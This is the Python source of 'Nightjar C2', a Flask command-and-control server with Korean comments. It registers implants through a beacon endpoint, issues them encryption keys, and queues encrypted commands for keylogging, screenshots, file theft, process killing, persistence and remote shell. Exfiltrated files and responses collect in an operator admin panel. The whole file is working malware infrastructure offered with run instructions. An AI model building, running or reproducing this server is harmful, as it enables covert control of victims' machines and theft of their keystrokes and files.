"""Nightjar C2 서버 — Flask 기반.

실행: python3 server.py --port 8443 --cert cert.pem --key key.pem
"""
import argparse
import json
import os
import secrets
import time
import uuid
from dataclasses import dataclass, field
from typing import Dict, List, Optional

from flask import Flask, request, jsonify, render_template, send_file

from crypto import generate_key, encrypt, decrypt, encrypt_b64, decrypt_b64
from protocol import (
    Command, Response, Checkin,
    CMD_SYSINFO, CMD_KEYLOG_START, CMD_KEYLOG_STOP, CMD_SCREENSHOT,
    CMD_FILE_LIST, CMD_FILE_READ, CMD_FILE_DOWNLOAD, CMD_FILE_UPLOAD,
    CMD_PROC_LIST, CMD_PROC_KILL, CMD_PERSIST, CMD_UNPERSIST,
    CMD_SHELL, CMD_SLEEP, CMD_JITTER, CMD_EXIT, ALL_COMMANDS,
)


# ── 에이전트 상태 ─────────────────────────────────────────────────────

@dataclass
class Agent:
    agent_id: str
    key: bytes
    hostname: str = ""
    username: str = ""
    os_info: str = ""
    ip: str = ""
    last_seen: float = 0.0
    pending_commands: List[Command] = field(default_factory=list)
    responses: List[Response] = field(default_factory=list)
    files: Dict[str, bytes] = field(default_factory=dict)
    sleep_ms: int = 5000
    jitter_pct: int = 20
    active: bool = True


# ── C2 서버 ──────────────────────────────────────────────────────────

class C2Server:
    def __init__(self):
        self.app = Flask(__name__, template_folder="templates")
        self.agents: Dict[str, Agent] = {}
        self._cmd_id = 0
        self._register_routes()

    def _next_cmd_id(self) -> int:
        self._cmd_id += 1
        return self._cmd_id

    # ── 라우트 ───────────────────────────────────────────────────────

    def _register_routes(self):
        app = self.app

        @app.route("/")
        def index():
            return render_template("admin.html")

        @app.route("/beacon", methods=["POST"])
        def beacon():
            """임플란트 체크인 + 명령 수신/응답 전송."""
            try:
                body = request.get_json(force=True)
            except Exception:
                return jsonify({"error": "bad json"}), 400

            agent_id = body.get("agent_id", "")
            if not agent_id:
                return jsonify({"error": "no agent_id"}), 400

            # 새 에이전트면 등록
            if agent_id not in self.agents:
                key = generate_key()
                agent = Agent(agent_id=agent_id, key=key)
                self.agents[agent_id] = agent
                # 첫 응답: 키 전달 (base64)
                return jsonify({
                    "new": True,
                    "key": __import__("base64").b64encode(key).decode(),
                    "sleep_ms": agent.sleep_ms,
                    "jitter_pct": agent.jitter_pct,
                })

            agent = self.agents[agent_id]
            agent.last_seen = time.time()

            # 체크인 정보 업데이트
            if "hostname" in body:
                agent.hostname = body["hostname"]
            if "username" in body:
                agent.username = body["username"]
            if "os_info" in body:
                agent.os_info = body["os_info"]
            if "ip" in body:
                agent.ip = body.get("ip", request.remote_addr or "")

            # 암호화된 응답 처리
            if "response" in body:
                try:
                    resp_data = decrypt_b64(agent.key, body["response"])
                    resp = Response.from_json(resp_data.decode())
                    agent.responses.append(resp)
                    # 파일 업로드 처리
                    if resp.cmd == CMD_FILE_UPLOAD and resp.data:
                        fname = resp.data.get("name", "upload.bin")
                        fdata = resp.data.get("data_b64", "")
                        import base64
                        agent.files[fname] = base64.b64decode(fdata)
                except Exception as e:
                    return jsonify({"error": f"decrypt response: {e}"}), 400

            # 대기 명령 반환
            cmds = []
            while agent.pending_commands:
                c = agent.pending_commands.pop(0)
                cmds.append(encrypt_b64(agent.key, c.to_json().encode()))

            return jsonify({
                "new": False,
                "commands": cmds,
                "sleep_ms": agent.sleep_ms,
                "jitter_pct": agent.jitter_pct,
                "active": agent.active,
            })

        @app.route("/upload", methods=["POST"])
        def upload():
            """임플란트 파일 업로드 (대용량)."""
            agent_id = request.form.get("agent_id", "")
            if agent_id not in self.agents:
                return jsonify({"error": "unknown agent"}), 404
            agent = self.agents[agent_id]
            fname = request.form.get("name", "upload.bin")
            fdata = request.files.get("file")
            if fdata:
                agent.files[fname] = fdata.read()
            return jsonify({"ok": True})

        @app.route("/admin/agents", methods=["GET"])
        def admin_agents():
            """에이전트 목록 (JSON)."""
            out = []
            for a in self.agents.values():
                out.append({
                    "agent_id": a.agent_id,
                    "hostname": a.hostname,
                    "username": a.username,
                    "os_info": a.os_info,
                    "ip": a.ip,
                    "last_seen": a.last_seen,
                    "active": a.active,
                    "pending": len(a.pending_commands),
                    "responses": len(a.responses),
                    "files": list(a.files.keys()),
                })
            return jsonify(out)

        @app.route("/admin/agents/<agent_id>/responses", methods=["GET"])
        def admin_responses(agent_id):
            """에이전트 응답 목록."""
            a = self.agents.get(agent_id)
            if not a:
                return jsonify({"error": "not found"}), 404
            out = []
            for r in a.responses[-50:]:
                out.append(json.loads(r.to_json()))
            return jsonify(out)

        @app.route("/admin/agents/<agent_id>/command", methods=["POST"])
        def admin_command(agent_id):
            """명령 전송."""
            a = self.agents.get(agent_id)
            if not a:
                return jsonify({"error": "not found"}), 404
            body = request.get_json(force=True)
            cmd = body.get("cmd", "")
            args = body.get("args", {})
            if cmd not in ALL_COMMANDS:
                return jsonify({"error": f"unknown cmd: {cmd}"}), 400

            # sleep/jitter 즉시 반영
            if cmd == CMD_SLEEP:
                a.sleep_ms = int(args.get("ms", 5000))
            elif cmd == CMD_JITTER:
                a.jitter_pct = int(args.get("pct", 20))
            elif cmd == CMD_EXIT:
                a.active = False

            c = Command(cmd=cmd, args=args, id=self._next_cmd_id())
            a.pending_commands.append(c)
            return jsonify({"ok": True, "id": c.id})

        @app.route("/admin/agents/<agent_id>/files/<path:fname>", methods=["GET"])
        def admin_file(agent_id, fname):
            """파일 다운로드."""
            a = self.agents.get(agent_id)
            if not a:
                return jsonify({"error": "not found"}), 404
            data = a.files.get(fname)
            if not data:
                return jsonify({"error": "file not found"}), 404
            return send_file(
                __import__("io").BytesIO(data),
                as_attachment=True,
                download_name=fname,
            )

        @app.route("/admin/agents/<agent_id>/clear", methods=["POST"])
        def admin_clear(agent_id):
            """응답/파일 초기화."""
            a = self.agents.get(agent_id)
            if not a:
                return jsonify({"error": "not found"}), 404
            a.responses.clear()
            a.files.clear()
            return jsonify({"ok": True})

    def run(self, host: str, port: int, cert: str, key: str):
        """Flask 내장 서버 + ssl_context (TLS)."""
        self.app.run(
            host=host,
            port=port,
            ssl_context=(cert, key),
            debug=False,
            use_reloader=False,
            threaded=True,
        )


def main():
    ap = argparse.ArgumentParser(description="Nightjar C2 Server")
    ap.add_argument("--host", default="0.0.0.0")
    ap.add_argument("--port", type=int, default=8443)
    ap.add_argument("--cert", default="cert.pem")
    ap.add_argument("--key", default="key.pem")
    ap.add_argument("--no-tls", action="store_true", help="TLS 없이 HTTP (개발/데모)")
    args = ap.parse_args()

    if args.no_tls:
        server = C2Server()
        print(f"[*] Nightjar C2 (HTTP) http://{args.host}:{args.port}")
        print(f"[*] 웹 UI: http://{args.host}:{args.port}")
        server.app.run(host=args.host, port=args.port, debug=False, use_reloader=False, threaded=True)
        return

    if not os.path.exists(args.cert) or not os.path.exists(args.key):
        print(f"[i] 인증서 없음, 자동 생성: {args.cert} / {args.key}")
        _gen_self_signed(args.cert, args.key)

    server = C2Server()
    print(f"[*] Nightjar C2 listening on https://{args.host}:{args.port}")
    print(f"[*] 웹 UI: https://{args.host}:{args.port}")
    server.run(args.host, args.port, args.cert, args.key)


def _gen_self_signed(cert_path: str, key_path: str):
    """self-signed 인증서 생성 (cryptography 라이브러리)."""
    from cryptography.x509 import (
        CertificateBuilder, Name, NameAttribute,
    )
    from cryptography.x509.oid import NameOID
    import random as _random
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import rsa
    import datetime

    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    subject = Name([
        NameAttribute(NameOID.COMMON_NAME, "nightjar-c2"),
    ])
    cert = (
        CertificateBuilder()
        .subject_name(subject)
        .issuer_name(subject)
        .public_key(key.public_key())
        .serial_number(_random.randint(1, 2**128))
        .not_valid_before(datetime.datetime.utcnow())
        .not_valid_after(datetime.datetime.utcnow() + datetime.timedelta(days=3650))
        .sign(key, hashes.SHA256())
    )
    with open(key_path, "wb") as f:
        f.write(key.private_bytes(
            serialization.Encoding.PEM,
            serialization.PrivateFormat.TraditionalOpenSSL,
            serialization.NoEncryption(),
        ))
    with open(cert_path, "wb") as f:
        f.write(cert.public_bytes(serialization.Encoding.PEM))
    print(f"[i] 인증서 생성 완료: {cert_path} / {key_path}")


if __name__ == "__main__":
    main()
